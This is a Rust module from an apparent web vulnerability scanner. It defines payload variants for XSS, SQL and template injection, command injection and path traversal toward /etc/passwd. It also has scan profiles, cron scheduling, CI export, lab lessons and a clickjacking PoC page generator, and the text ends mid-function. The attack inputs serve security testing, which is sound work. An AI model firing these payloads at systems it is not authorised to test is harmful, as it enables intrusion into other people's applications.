//! v0.6 Burp-gap slices, pure logic: payload variants, scan profiles,
//! scheduling, CI export, target analysis, Academy lessons,
//! clickjacking recorder PoC, HTTP/2 raw frames, session rule chains,
//! update checks, plugin registry checksums, team comments/tokens.
//! No sockets here.

use crate::findings::Finding;
use crate::store2::Endpoint;
use crate::{now_secs, HistoryEntry, Store};
use anyhow::{anyhow, Result};
use rusqlite::params;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashSet};

pub fn sha256_hex(data: &[u8]) -> String {
    let mut hasher = Sha256::new();
    hasher.update(data);
    format!("{:x}", hasher.finalize())
}

// ------------------------------------------------------------ payload variants

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct PayloadVariant {
    pub check: String,
    pub name: String,
    pub context: String,
    pub probe: String,
    pub control: String,
    /// Substring that proves the probe worked (marker substituted).
    pub marker: String,
}

/// Context-aware payload variants per class. `{token}` is replaced by
/// the scanner with a unique marker; `{original}` with the original
/// parameter value. Controls stay inert so reflection alone never
/// false-positives.
pub fn payload_variants(check: &str) -> Vec<PayloadVariant> {
    let v = |name: &str, context: &str, probe: &str, control: &str, marker: &str| PayloadVariant {
        check: check.to_string(),
        name: name.to_string(),
        context: context.to_string(),
        probe: probe.to_string(),
        control: control.to_string(),
        marker: marker.to_string(),
    };
    match check {
        "xss" => vec![
            v(
                "svg-onload",
                "html",
                "fumbo{token}\"><svg onload=alert({token})>",
                "fumbo{token}control",
                "<svg onload=",
            ),
            v(
                "img-onerror",
                "html",
                "fumbo{token}\"><img src=x onerror=alert({token})>",
                "fumbo{token}control",
                "<img src=x onerror=",
            ),
            v(
                "attr-breakout",
                "attribute",
                "\" onmouseover=\"alert({token})\" x=\"fumbo{token}",
                "fumbo{token}control",
                "onmouseover=\"alert(",
            ),
            v(
                "js-string",
                "javascript",
                "';alert({token});//fumbo{token}",
                "fumbo{token}control",
                "';alert(",
            ),
            v(
                "href-javascript",
                "href",
                "javascript:alert({token})//fumbo{token}",
                "fumbo{token}control",
                "javascript:alert(",
            ),
            v(
                "case-waf",
                "html-waf",
                "fumbo{token}\"><SvG OnLoAd=alert({token})>",
                "fumbo{token}control",
                "OnLoAd=alert(",
            ),
            v(
                "entity-waf",
                "html-waf",
                "fumbo{token}\"><svg><animate onbegin=alert({token})>",
                "fumbo{token}control",
                "<animate onbegin=",
            ),
        ],
        "sqli" => vec![
            v("single-quote", "string", "{original}'", "{original}''", ""),
            v(
                "double-quote",
                "string",
                "{original}\"",
                "{original}\"\"",
                "",
            ),
            v("paren-quote", "string", "{original}')", "{original}'')", ""),
            v(
                "comment",
                "string",
                "{original}'-- -",
                "{original}''-- -",
                "",
            ),
            v("numeric-minus", "numeric", "{original}-0", "{original}", ""),
            v(
                "inline-comment-waf",
                "string-waf",
                "{original}'/**/AND/**/1=1-- -",
                "{original}''/**/AND/**/1=2-- -",
                "",
            ),
            v(
                "urlencode-waf",
                "string-waf",
                "{original}%27",
                "{original}%27%27",
                "",
            ),
        ],
        "ssti" => vec![
            v(
                "jinja-twig",
                "template",
                "{{731*719}}",
                "{731*719}",
                "525589",
            ),
            v(
                "dollar-brace",
                "template",
                "${731*719}",
                "$731*719",
                "525589",
            ),
            v(
                "erb",
                "template",
                "<%= 731*719 %>",
                "<% 731*719 %>",
                "525589",
            ),
            v("hash-brace", "template", "#{731*719}", "#731*719", "525589"),
            v(
                "jinja-filter-waf",
                "template-waf",
                "{{731|attr('__mul__')(719)}}",
                "{731*719}",
                "525589",
            ),
        ],
        "cmdi" => vec![
            v(
                "semicolon",
                "shell",
                "{original}; echo FUMBO$((731*719))",
                "{original}; echo fumbo-control-{token}",
                "FUMBO525589",
            ),
            v(
                "pipe",
                "shell",
                "{original}|echo FUMBO$((731*719))",
                "{original}|echo fumbo-control-{token}",
                "FUMBO525589",
            ),
            v(
                "and-and",
                "shell",
                "{original}&&echo FUMBO$((731*719))",
                "{original}&&echo fumbo-control-{token}",
                "FUMBO525589",
            ),
            v(
                "subshell",
                "shell",
                "{original}$(echo FUMBO$((731*719)))",
                "{original}$(echo fumbo-control-{token})",
                "FUMBO525589",
            ),
            v(
                "backtick",
                "shell",
                "{original}`echo FUMBO$((731*719))`",
                "{original}`echo fumbo-control-{token}`",
                "FUMBO525589",
            ),
            v(
                "newline-waf",
                "shell-waf",
                "{original}%0aecho FUMBO$((731*719))",
                "{original}%0aecho fumbo-control-{token}",
                "FUMBO525589",
            ),
        ],
        "traversal" => vec![
            v(
                "plain",
                "path",
                "../../../../etc/passwd",
                "fumbo-nonexistent-{token}.txt",
                "root:x:0:0:",
            ),
            v(
                "encoded-slash",
                "path-waf",
                "..%2f..%2f..%2f..%2fetc%2fpasswd",
                "fumbo-nonexistent-{token}.txt",
                "root:x:0:0:",
            ),
            v(
                "double-encoded",
                "path-waf",
                "..%252f..%252f..%252f..%252fetc%252fpasswd",
                "fumbo-nonexistent-{token}.txt",
                "root:x:0:0:",
            ),
            v(
                "dotdot-semicolon",
                "path-waf",
                "..;/..;/..;/..;/etc/passwd",
                "fumbo-nonexistent-{token}.txt",
                "root:x:0:0:",
            ),
            v(
                "windows",
                "path",
                "..\\..\\..\\..\\windows\\win.ini",
                "fumbo-nonexistent-{token}.txt",
                "[extensions]",
            ),
            // DVWA proof: app installed deep in a home directory, four
            // ups never reach filesystem root. Deep and absolute
            // variants cover real install depths.
            v(
                "deep",
                "path",
                "../../../../../../../../etc/passwd",
                "fumbo-nonexistent-{token}.txt",
                "root:x:0:0:",
            ),
            v(
                "absolute",
                "path",
                "/etc/passwd",
                "fumbo-nonexistent-{token}.txt",
                "root:x:0:0:",
            ),
        ],
        "redirect" => vec![
            v(
                "absolute",
                "url",
                "https://fumbo.invalid/{token}",
                "/fumbo-control-{token}",
                "fumbo.invalid",
            ),
            v(
                "protocol-relative",
                "url-waf",
                "//fumbo.invalid/{token}",
                "/fumbo-control-{token}",
                "fumbo.invalid",
            ),
            v(
                "backslash",
                "url-waf",
                "\\\\fumbo.invalid\\{token}",
                "/fumbo-control-{token}",
                "fumbo.invalid",
            ),
            v(
                "at-sign",
                "url-waf",
                "https://example.com@fumbo.invalid/{token}",
                "/fumbo-control-{token}",
                "fumbo.invalid",
            ),
        ],
        _ => Vec::new(),
    }
}

pub fn fill_variant(template: &str, token: &str, original: &str) -> String {
    template
        .replace("{token}", token)
        .replace("{original}", original)
}

// ------------------------------------------------------------ scan profiles

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct ScanProfile {
    pub name: String,
    pub checks: Vec<String>,
    pub budget: usize,
    pub delay_ms: u64,
    pub depth: usize,
    pub max_pages: usize,
    pub description: String,
}

pub fn builtin_profiles() -> Vec<ScanProfile> {
    vec![
        ScanProfile {
            name: "quick".into(),
            checks: vec![
                "xss".into(),
                "sqli".into(),
                "redirect".into(),
                "traversal".into(),
                "cors".into(),
            ],
            budget: 100,
            delay_ms: 0,
            depth: 2,
            max_pages: 50,
            description: "Fast first pass: top classes, small budget.".into(),
        },
        ScanProfile {
            name: "standard".into(),
            checks: vec![
                "xss".into(),
                "sqli".into(),
                "sqli-bool".into(),
                "redirect".into(),
                "traversal".into(),
                "ssti".into(),
                "cmdi".into(),
                "cors".into(),
                "host-header".into(),
                "crlf".into(),
                "cache".into(),
                "hpp".into(),
            ],
            budget: 500,
            delay_ms: 50,
            depth: 3,
            max_pages: 200,
            description: "Balanced audit for one target.".into(),
        },
        ScanProfile {
            name: "deep".into(),
            checks: vec![
                "xss".into(),
                "sqli".into(),
                "sqli-bool".into(),
                "sqli-time".into(),
                "ssti".into(),
                "cmdi".into(),
                "ldap".into(),
                "xpath".into(),
                "crlf".into(),
                "cors".into(),
                "host-header".into(),
                "cache".into(),
                "redirect".into(),
                "traversal".into(),
                "stored-xss".into(),
                "auth-bypass".into(),
                "prototype-pollution".into(),
                "graphql-batch".into(),
                "hpp".into(),
                "second-order".into(),
                "deserialization".into(),
                "smuggling".into(),
                "race".into(),
            ],
            budget: 2000,
            delay_ms: 100,
            depth: 4,
            max_pages: 500,
            description: "Full catalog with variants. Slow, thorough, budget-capped.".into(),
        },
        ScanProfile {
            name: "api".into(),
            checks: vec![
                "sqli".into(),
                "sqli-bool".into(),
                "cors".into(),
                "host-header".into(),
                "prototype-pollution".into(),
                "graphql-batch".into(),
                "hpp".into(),
                "auth-bypass".into(),
                "cache".into(),
            ],
            budget: 400,
            delay_ms: 50,
            depth: 2,
            max_pages: 100,
            description: "API-focused: auth, CORS, injection, GraphQL.".into(),
        },
        ScanProfile {
            name: "passive-only".into(),
            checks: Vec::new(),
            budget: 0,
            delay_ms: 0,
            depth: 3,
            max_pages: 200,
            description: "Crawl and passive checks only. Sends no attack traffic.".into(),
        },
    ]
}

impl Store {
    pub fn profile_save(&self, profile: &ScanProfile) -> Result<()> {
        self.conn().execute(
            "INSERT INTO scan_profiles (name, json) VALUES (?1, ?2)
             ON CONFLICT(name) DO UPDATE SET json = ?2",
            params![profile.name, serde_json::to_string(profile)?],
        )?;
        Ok(())
    }
    pub fn profiles(&self) -> Result<Vec<ScanProfile>> {
        let mut out = builtin_profiles();
        let mut stmt = self
            .conn()
            .prepare("SELECT json FROM scan_profiles ORDER BY name")?;
        let rows = stmt.query_map([], |r| r.get::<_, String>(0))?;
        for row in rows {
            if let Ok(profile) = serde_json::from_str::<ScanProfile>(&row?) {
                out.retain(|p| p.name != profile.name);
                out.push(profile);
            }
        }
        out.sort_by(|a, b| a.name.cmp(&b.name));
        Ok(out)
    }
    pub fn profile(&self, name: &str) -> Result<ScanProfile> {
        self.profiles()?
            .into_iter()
            .find(|p| p.name == name)
            .ok_or_else(|| anyhow!("unknown scan profile {name}"))
    }
}

// ------------------------------------------------------------ scheduling

/// Minimal cron: five fields (minute hour day-of-month month
/// day-of-week), each `*`, a number, `*/n`, or a comma list.
/// Day-of-week 0 and 7 are Sunday.
pub fn cron_matches(
    expr: &str,
    minute: u32,
    hour: u32,
    dom: u32,
    month: u32,
    dow: u32,
) -> Result<bool> {
    let fields: Vec<&str> = expr.split_whitespace().collect();
    if fields.len() != 5 {
        return Err(anyhow!("cron needs 5 fields: minute hour dom month dow"));
    }
    let values = [minute, hour, dom, month, dow % 7];
    for (field, value) in fields.iter().zip(values.iter()) {
        if !cron_field_matches(field, *value)? {
            return Ok(false);
        }
    }
    Ok(true)
}

fn cron_field_matches(field: &str, value: u32) -> Result<bool> {
    for part in field.split(',') {
        if part == "*" {
            return Ok(true);
        }
        if let Some(step) = part.strip_prefix("*/") {
            let step: u32 = step.parse().map_err(|_| anyhow!("bad cron step {part}"))?;
            if step > 0 && value.is_multiple_of(step) {
                return Ok(true);
            }
            continue;
        }
        if let Some((lo, hi)) = part.split_once('-') {
            let lo: u32 = lo.parse().map_err(|_| anyhow!("bad cron range {part}"))?;
            let hi: u32 = hi.parse().map_err(|_| anyhow!("bad cron range {part}"))?;
            if value >= lo && value <= hi {
                return Ok(true);
            }
            continue;
        }
        let n: u32 = part.parse().map_err(|_| anyhow!("bad cron field {part}"))?;
        if n == value || (value == 0 && n == 7) {
            return Ok(true);
        }
    }
    Ok(false)
}

/// Next run strictly after `after_ts` (unix seconds, UTC), searching
/// minute by minute up to 366 days.
pub fn cron_next(expr: &str, after_ts: i64) -> Result<i64> {
    // Validate once.
    cron_matches(expr, 0, 0, 1, 1, 0)?;
    let mut ts = after_ts - after_ts.rem_euclid(60) + 60;
    for _ in 0..(366 * 24 * 60) {
        let (minute, hour, dom, month, dow) = ts_parts(ts);
        if cron_matches(expr, minute, hour, dom, month, dow)? {
            return Ok(ts);
        }
        ts += 60;
    }
    Err(anyhow!("cron {expr} never fires within a year"))
}

/// UTC parts from unix seconds without a date crate.
pub fn ts_parts(ts: i64) -> (u32, u32, u32, u32, u32) {
    let days = ts.div_euclid(86400);
    let secs = ts.rem_euclid(86400);
    let minute = (secs % 3600 / 60) as u32;
    let hour = (secs / 3600) as u32;
    // 1970-01-01 was a Thursday (dow 4).
    let dow = (days + 4).rem_euclid(7) as u32;
    // Civil from days (Howard Hinnant algorithm).
    let z = days + 719468;
    let era = z.div_euclid(146097);
    let doe = z.rem_euclid(146097);
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let dom = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let month = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    let _ = y;
    (minute, hour, dom, month, dow)
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct Schedule {
    pub id: i64,
    pub name: String,
    pub cron: String,
    pub profile: String,
    pub seed: String,
    pub enabled: bool,
    pub last_run: i64,
    pub next_run: i64,
}

impl Store {
    pub fn schedule_add(&self, name: &str, cron: &str, profile: &str, seed: &str) -> Result<i64> {
        let next = cron_next(cron, now_secs())?;
        self.conn().execute(
            "INSERT INTO schedules (name,cron,profile,seed,enabled,last_run,next_run) VALUES (?1,?2,?3,?4,1,0,?5)",
            params![name, cron, profile, seed, next],
        )?;
        Ok(self.conn().last_insert_rowid())
    }
    pub fn schedules(&self) -> Result<Vec<Schedule>> {
        let mut stmt = self.conn().prepare(
            "SELECT id,name,cron,profile,seed,enabled,last_run,next_run FROM schedules ORDER BY id",
        )?;
        let rows = stmt.query_map([], |row| {
            Ok(Schedule {
                id: row.get(0)?,
                name: row.get(1)?,
                cron: row.get(2)?,
                profile: row.get(3)?,
                seed: row.get(4)?,
                enabled: row.get::<_, i64>(5)? != 0,
                last_run: row.get(6)?,
                next_run: row.get(7)?,
            })
        })?;
        let mut out = Vec::new();
        for r in rows {
            out.push(r?);
        }
        Ok(out)
    }
    pub fn schedule_due(&self, now: i64) -> Result<Vec<Schedule>> {
        Ok(self
            .schedules()?
            .into_iter()
            .filter(|s| s.enabled && s.next_run <= now)
            .collect())
    }
    pub fn schedule_mark_run(&self, id: i64) -> Result<()> {
        let schedule = self
            .schedules()?
            .into_iter()
            .find(|s| s.id == id)
            .ok_or_else(|| anyhow!("schedule {id} not found"))?;
        let now = now_secs();
        let next = cron_next(&schedule.cron, now)?;
        self.conn().execute(
            "UPDATE schedules SET last_run = ?1, next_run = ?2 WHERE id = ?3",
            params![now, next, id],
        )?;
        Ok(())
    }
    pub fn schedule_remove(&self, id: i64) -> Result<()> {
        self.conn()
            .execute("DELETE FROM schedules WHERE id = ?1", params![id])?;
        Ok(())
    }
}

/// CI YAML that runs Fumbo against a target you own. The target and
/// scope come from CI secrets/variables, never hardcoded by Fumbo.
pub fn ci_yaml(platform: &str, profile: &ScanProfile) -> Result<String> {
    let checks = profile
        .checks
        .iter()
        .map(|c| format!("--check {c}"))
        .collect::<Vec<_>>()
        .join(" ");
    match platform {
        "github" => Ok(format!(
            "# Fumbo scan in GitHub Actions. Set FUMBO_TARGET and FUMBO_SCOPE\n\
             # as repository variables for a target you own or may test.\n\
             name: fumbo-scan\n\
             on:\n  workflow_dispatch:\n  schedule:\n    - cron: \"17 3 * * 1\"\n\
             jobs:\n  scan:\n    runs-on: ubuntu-latest\n    steps:\n\
             \x20     - uses: actions/checkout@v4\n\
             \x20     - name: Build Fumbo\n        run: cargo build --release\n\
             \x20     - name: Crawl and passive\n        run: ./target/release/fumbo --project ci.fumbo crawl \"$FUMBO_TARGET\" --scope \"$FUMBO_SCOPE\" --depth {} --max-pages {}\n\
             \x20     - name: Active scan (profile {})\n        run: ./target/release/fumbo --project ci.fumbo scan-active {} --budget {} --scope \"$FUMBO_SCOPE\"\n\
             \x20     - name: Report\n        run: ./target/release/fumbo --project ci.fumbo report --format markdown --out fumbo-report.md\n\
             \x20     - uses: actions/upload-artifact@v4\n        with:\n          name: fumbo-report\n          path: fumbo-report.md\n\
             env:\n  FUMBO_TARGET: ${{{{ vars.FUMBO_TARGET }}}}\n  FUMBO_SCOPE: ${{{{ vars.FUMBO_SCOPE }}}}\n",
            profile.depth, profile.max_pages, profile.name, checks, profile.budget
        )),
        "gitlab" => Ok(format!(
            "# Fumbo scan in GitLab CI. Set FUMBO_TARGET and FUMBO_SCOPE as\n\
             # CI/CD variables for a target you own or may test.\n\
             fumbo-scan:\n  image: rust:1\n  stage: test\n  script:\n\
             \x20   - cargo build --release\n\
             \x20   - ./target/release/fumbo --project ci.fumbo crawl \"$FUMBO_TARGET\" --scope \"$FUMBO_SCOPE\" --depth {} --max-pages {}\n\
             \x20   - ./target/release/fumbo --project ci.fumbo scan-active {} --budget {} --scope \"$FUMBO_SCOPE\"\n\
             \x20   - ./target/release/fumbo --project ci.fumbo report --format markdown --out fumbo-report.md\n\
             \x20 artifacts:\n    paths:\n      - fumbo-report.md\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\"\n    - if: $CI_PIPELINE_SOURCE == \"web\"\n",
            profile.depth, profile.max_pages, checks, profile.budget
        )),
        other => Err(anyhow!("platform must be github or gitlab, not {other}")),
    }
}

// ------------------------------------------------------------ target analysis

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct TargetAnalysis {
    pub hosts: Vec<String>,
    pub endpoint_count: usize,
    pub param_count: usize,
    pub methods: BTreeMap<String, usize>,
    pub statuses: BTreeMap<String, usize>,
    pub technologies: Vec<String>,
    pub auth_surface: Vec<String>,
    pub upload_surface: Vec<String>,
    pub api_surface: Vec<String>,
    pub findings_by_severity: BTreeMap<String, usize>,
    pub top_risks: Vec<String>,
    pub suggested_next: Vec<String>,
}

pub fn target_analysis(
    endpoints: &[Endpoint],
    findings: &[Finding],
    history: &[HistoryEntry],
) -> TargetAnalysis {
    let mut hosts: Vec<String> = endpoints.iter().map(|e| e.host.clone()).collect();
    hosts.sort();
    hosts.dedup();
    let mut methods: BTreeMap<String, usize> = BTreeMap::new();
    let mut statuses: BTreeMap<String, usize> = BTreeMap::new();
    let mut params: HashSet<String> = HashSet::new();
    let mut auth_surface = Vec::new();
    let mut upload_surface = Vec::new();
    let mut api_surface = Vec::new();
    for ep in endpoints {
        *methods.entry(ep.method.clone()).or_insert(0) += 1;
        if let Some(status) = ep.status {
            *statuses.entry(status.to_string()).or_insert(0) += 1;
        }
        for p in &ep.params {
            params.insert(format!("{}{}?{}", ep.host, ep.path, p));
        }
        let path = ep.path.to_lowercase();
        if [
            "login", "auth", "account", "admin", "password", "reset", "session", "token",
        ]
        .iter()
        .any(|w| path.contains(w))
        {
            auth_surface.push(format!("{} {}{}", ep.method, ep.host, ep.path));
        }
        if path.contains("upload") || ep.params.iter().any(|p| p == "file" || p == "avatar") {
            upload_surface.push(format!("{} {}{}", ep.method, ep.host, ep.path));
        }
        if path.contains("/api") || path.contains("graphql") || path.contains("swagger") {
            api_surface.push(format!("{} {}{}", ep.method, ep.host, ep.path));
        }
    }
    let mut technologies: Vec<String> = Vec::new();
    for entry in history {
        for line in entry.resp_head.lines().skip(1) {
            if let Some((k, v)) = line.split_once(':') {
                let k = k.trim().to_lowercase();
                if k == "server" || k == "x-powered-by" || k == "x-generator" {
                    let tech = format!("{}: {}", k, v.trim());
                    if !technologies.contains(&tech) {
                        technologies.push(tech);
                    }
                }
            }
        }
    }
    let mut findings_by_severity: BTreeMap<String, usize> = BTreeMap::new();
    for f in findings {
        *findings_by_severity.entry(f.severity.clone()).or_insert(0) += 1;
    }
    let mut top_risks: Vec<String> = findings
        .iter()
        .filter(|f| f.severity == "critical" || f.severity == "high")
        .take(10)
        .map(|f| format!("[{}] {} on {}{}", f.severity, f.title, f.host, f.path))
        .collect();
    top_risks.dedup();
    let mut suggested_next = Vec::new();
    if !auth_surface.is_empty() {
        suggested_next
            .push("Run the authz matrix and session handling checks on the auth surface.".into());
    }
    if !upload_surface.is_empty() {
        suggested_next.push("Test upload type checks manually with harmless canary files.".into());
    }
    if !api_surface.is_empty() {
        suggested_next
            .push("Import the API spec or run GraphQL checks; try the api scan profile.".into());
    }
    if findings.is_empty() {
        suggested_next.push("No findings yet: crawl deeper, then run the standard profile.".into());
    } else {
        suggested_next.push("Write bounty reports for confirmed high findings; mark false positives to train the brain.".into());
    }
    TargetAnalysis {
        hosts,
        endpoint_count: endpoints.len(),
        param_count: params.len(),
        methods,
        statuses,
        technologies,
        auth_surface,
        upload_surface,
        api_surface,
        findings_by_severity,
        top_risks,
        suggested_next,
    }
}

pub fn target_analysis_markdown(a: &TargetAnalysis) -> String {
    format!(
        "# Target analysis\n\nHosts: {}\nEndpoints: {} ({} parameters)\nMethods: {:?}\nStatuses: {:?}\nTechnologies: {}\n\n## Auth surface\n{}\n\n## Upload surface\n{}\n\n## API surface\n{}\n\n## Findings by severity\n{:?}\n\n## Top risks\n{}\n\n## Suggested next steps\n{}\n",
        a.hosts.join(", "),
        a.endpoint_count,
        a.param_count,
        a.methods,
        a.statuses,
        if a.technologies.is_empty() { "unknown".into() } else { a.technologies.join(", ") },
        list_or_none(&a.auth_surface),
        list_or_none(&a.upload_surface),
        list_or_none(&a.api_surface),
        a.findings_by_severity,
        list_or_none(&a.top_risks),
        a.suggested_next.iter().map(|s| format!("- {s}")).collect::<Vec<_>>().join("\n"),
    )
}

fn list_or_none(items: &[String]) -> String {
    if items.is_empty() {
        "- none seen".to_string()
    } else {
        items
            .iter()
            .map(|i| format!("- {i}"))
            .collect::<Vec<_>>()
            .join("\n")
    }
}

// ------------------------------------------------------------ Academy

#[derive(Clone, Debug, Serialize)]
pub struct Lesson {
    pub id: &'static str,
    pub title: &'static str,
    pub lab: &'static str,
    pub goal: &'static str,
    pub steps: &'static [&'static str],
    pub expected_check: &'static str,
    pub explain: &'static str,
}

pub fn academy_lessons() -> Vec<Lesson> {
    vec![
        Lesson {
            id: "xss-reflected",
            title: "Reflected XSS in the shop search",
            lab: "shop",
            goal: "Find and prove reflected cross-site scripting.",
            steps: &[
                "Start the shop lab from the Labs tab.",
                "Crawl http://127.0.0.1:18081/ so /search?q= lands in the site map.",
                "Run Active scan, or hunt plan and approve the xss proposal.",
                "Open the finding and read the baseline/control/probe evidence.",
            ],
            expected_check: "reflected-xss",
            explain: "The search page echoes q into HTML without encoding, so a script payload runs in the victim browser. Fix: contextually encode output and add a CSP.",
        },
        Lesson {
            id: "sqli-error",
            title: "Error-based SQL injection",
            lab: "shop",
            goal: "Break a SQL query with a quote and read the error.",
            steps: &[
                "Crawl the shop lab.",
                "Send /item?id=1' in Repeater and compare with id=1''.",
                "Run the sqli active check and check the evidence history ids.",
            ],
            expected_check: "sqli-error",
            explain: "Input is concatenated into SQL. A single quote breaks the string; doubling it is the inert control. Fix: parameterized queries.",
        },
        Lesson {
            id: "open-redirect",
            title: "Open redirect",
            lab: "shop",
            goal: "Send a victim from a trusted link to an attacker site.",
            steps: &[
                "Open /go?next=/home and note the Location header.",
                "Change next to an absolute URL and resend.",
                "Try the protocol-relative variant //fumbo.invalid/ too.",
            ],
            expected_check: "open-redirect",
            explain: "Redirect targets from users must be allowlisted to local paths. Absolute and protocol-relative URLs both count.",
        },
        Lesson {
            id: "path-traversal",
            title: "Path traversal and encoding bypasses",
            lab: "shop",
            goal: "Read /etc/passwd through the file parameter.",
            steps: &[
                "Fetch /file?name=readme.txt.",
                "Try name=../../../../etc/passwd.",
                "Compare encoded variants ..%2f and double-encoded ..%252f.",
            ],
            expected_check: "path-traversal",
            explain: "Paths must resolve inside an allowlisted directory after all decoding. Each decoding layer is a bypass chance.",
        },
        Lesson {
            id: "idor-jwt-graphql",
            title: "IDOR, weak JWT and GraphQL introspection",
            lab: "api",
            goal: "Read other users, crack a weak token secret, map the API.",
            steps: &[
                "Start the api lab and crawl it.",
                "Change /api/users?id=1 to id=2 with no auth.",
                "Fetch /api/token and run fumbo jwt on the token.",
                "Run fumbo graphql http://127.0.0.1:18082/graphql --budget 10.",
            ],
            expected_check: "idor-hint",
            explain: "Authentication is not authorization: every object needs an ownership check. JWT secrets must be long and random; introspection maps your API for attackers.",
        },
        Lesson {
            id: "auth-session-csrf",
            title: "Session cookies and CSRF",
            lab: "auth",
            goal: "Spot missing cookie flags and a tokenless money form.",
            steps: &[
                "Start the auth lab and crawl it.",
                "Read passive findings on /login: password over HTTP, cookie flags.",
                "Open /transfer and note there is no anti-CSRF token.",
                "Generate a CSRF PoC from a captured transfer request.",
            ],
            expected_check: "form-no-csrf-hint",
            explain: "Cookies need Secure, HttpOnly and SameSite. State-changing forms need unpredictable anti-CSRF tokens, checked server-side.",
        },
        Lesson {
            id: "hunt-planner",
            title: "Agent hunt with approval",
            lab: "shop",
            goal: "Let the planner rank attacks; you approve what runs.",
            steps: &[
                "fumbo hunt start \"shop bugs\" --budget 300",
                "fumbo hunt plan 1 --seed http://127.0.0.1:18081/ --scope 127.0.0.1",
                "Read the ranked proposals. Nothing active has been sent.",
                "fumbo hunt run 1 --approve-top 2 --scope 127.0.0.1",
                "Check findings, next-round proposals and the audit log.",
            ],
            expected_check: "reflected-xss",
            explain: "The planner is deterministic: param patterns, tech fingerprint and brain history rank proposals. Approval, budget, scope and audit still gate every request.",
        },
    ]
}

// ------------------------------------------------------------ clickjacking recorder

/// Clickbandit-style recorder PoC: frames the target, records clicks
/// with coordinates and timestamps, and exports a replayable page
/// that shows where the victim would click. Local file, no network
/// beyond framing the target the user named.
pub fn clickjack_recorder_poc(url: &str) -> String {
    let safe_url = url.replace('"', "&quot;");
    format!(
        r#"<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Fumbo clickjacking recorder</title>
<style>body{{font-family:system-ui,sans-serif;margin:16px}}
#stage{{position:relative;width:900px;height:560px;border:2px solid #888}}
iframe{{width:900px;height:560px;border:0;opacity:0.85}}
#overlay{{position:absolute;inset:0;cursor:crosshair}}
.dot{{position:absolute;width:14px;height:14px;border-radius:50%;background:red;opacity:.8;pointer-events:none}}
pre{{background:#111;color:#ddd;padding:10px;overflow:auto}}</style></head>
<body>
<h2>Clickjacking recorder for {safe_url}</h2>
<p>If the target renders below, it can be framed. Click where a victim
would be tricked into clicking; each click is recorded with coordinates.
Export builds a standalone PoC page with the recorded click markers.</p>
<div id="stage">
<iframe src="{safe_url}"></iframe>
<div id="overlay"></div>
</div>
<button onclick="exportPoc()">Export PoC page</button>
<button onclick="clearClicks()">Clear</button>
<pre id="log">no clicks yet</pre>
<script>
var clicks = [];
var stage = document.getElementById('stage');
document.getElementById('overlay').addEventListener('click', function(e) {{
  var rect = stage.getBoundingClientRect();
  var x = Math.round(e.clientX - rect.left), y = Math.round(e.clientY - rect.top);
  clicks.push({{x: x, y: y, t: Date.now()}});
  var dot = document.createElement('div');
  dot.className = 'dot'; dot.style.left = (x - 7) + 'px'; dot.style.top = (y - 7) + 'px';
  stage.appendChild(dot);
  document.getElementById('log').textContent = JSON.stringify(clicks, null, 2);
}});
function clearClicks() {{ clicks = []; document.querySelectorAll('.dot').forEach(d => d.remove());
  document.getElementById('log').textContent = 'no clicks yet'; }}
function exportPoc() {{
  var markers = clicks.map(c =>
    '<div style="position:absolute;left:' + (c.x - 7) + 'px;top:' + (c.y - 7) +
    'px;width:14px;height:14px;border-radius:50%;background:red;opacity:.8"></div>').join('');
  var html = '<!DOCTYPE html><html><body><h2>Click here to win</h2>' +
    '<div style="position:relative;width:900px;height:560px">' +
    '<iframe src="{safe_url}" style="width:900px;height:560px;border:0;opacity:0.15"></iframe>' +
    markers + '</div><p>Recorded clicks: ' + JSON.stringify(clicks) + '</p></body></html>';
  var a = document.createElement('a');
  a.href = URL.createObjectURL(new Blob([html], {{type: 'text/html'}}));
  a.download = 'clickjack-poc.html'; a.click();
}}
</script>
</body></html>"#
    )
}

// ------------------------------------------------------------ HTTP/2 raw frames

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct H2Frame {
    pub length: usize,
    pub frame_type: String,
    pub flags: u8,
    pub stream_id: u32,
    pub payload_hex: String,
    pub payload_text: String,
}

pub fn h2_frame_type_name(t: u8) -> &'static str {
    match t {
        0x0 => "DATA",
        0x1 => "HEADERS",
        0x2 => "PRIORITY",
        0x3 => "RST_STREAM",
        0x4 => "SETTINGS",
        0x5 => "PUSH_PROMISE",
        0x6 => "PING",
        0x7 => "GOAWAY",
        0x8 => "WINDOW_UPDATE",
        0x9 => "CONTINUATION",
        _ => "UNKNOWN",
    }
}

/// Parse raw HTTP/2 frames (9-byte headers) from captured bytes,
/// skipping the client connection preface when present.
pub fn parse_h2_frames(data: &[u8]) -> Vec<H2Frame> {
    let mut offset = 0usize;
    const PREFACE: &[u8] = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
    if data.starts_with(PREFACE) {
        offset = PREFACE.len();
    }
    let mut frames = Vec::new();
    while offset + 9 <= data.len() {
        let length = ((data[offset] as usize) << 16)
            | ((data[offset + 1] as usize) << 8)
            | data[offset + 2] as usize;
        let frame_type = data[offset + 3];
        let flags = data[offset + 4];
        let stream_id = u32::from_be_bytes([
            data[offset + 5] & 0x7f,
            data[offset + 6],
            data[offset + 7],
            data[offset + 8],
        ]);
        let payload_start = offset + 9;
        let payload_end = (payload_start + length).min(data.len());
        let payload = &data[payload_start..payload_end];
        frames.push(H2Frame {
            length,
            frame_type: h2_frame_type_name(frame_type).to_string(),
            flags,
            stream_id,
            payload_hex: payload.iter().map(|b| format!("{b:02x}")).collect(),
            payload_text: String::from_utf8_lossy(payload).chars().take(200).collect(),
        });
        offset = payload_start + length;
        if frames.len() >= 200 {
            break;
        }
    }
    frames
}

/// Build one raw HTTP/2 frame for the frame editor / repeater.
pub fn build_h2_frame(
    frame_type: &str,
    flags: u8,
    stream_id: u32,
    payload: &[u8],
) -> Result<Vec<u8>> {
    let t = match frame_type.to_uppercase().as_str() {
        "DATA" => 0x0,
        "HEADERS" => 0x1,
        "PRIORITY" => 0x2,
        "RST_STREAM" => 0x3,
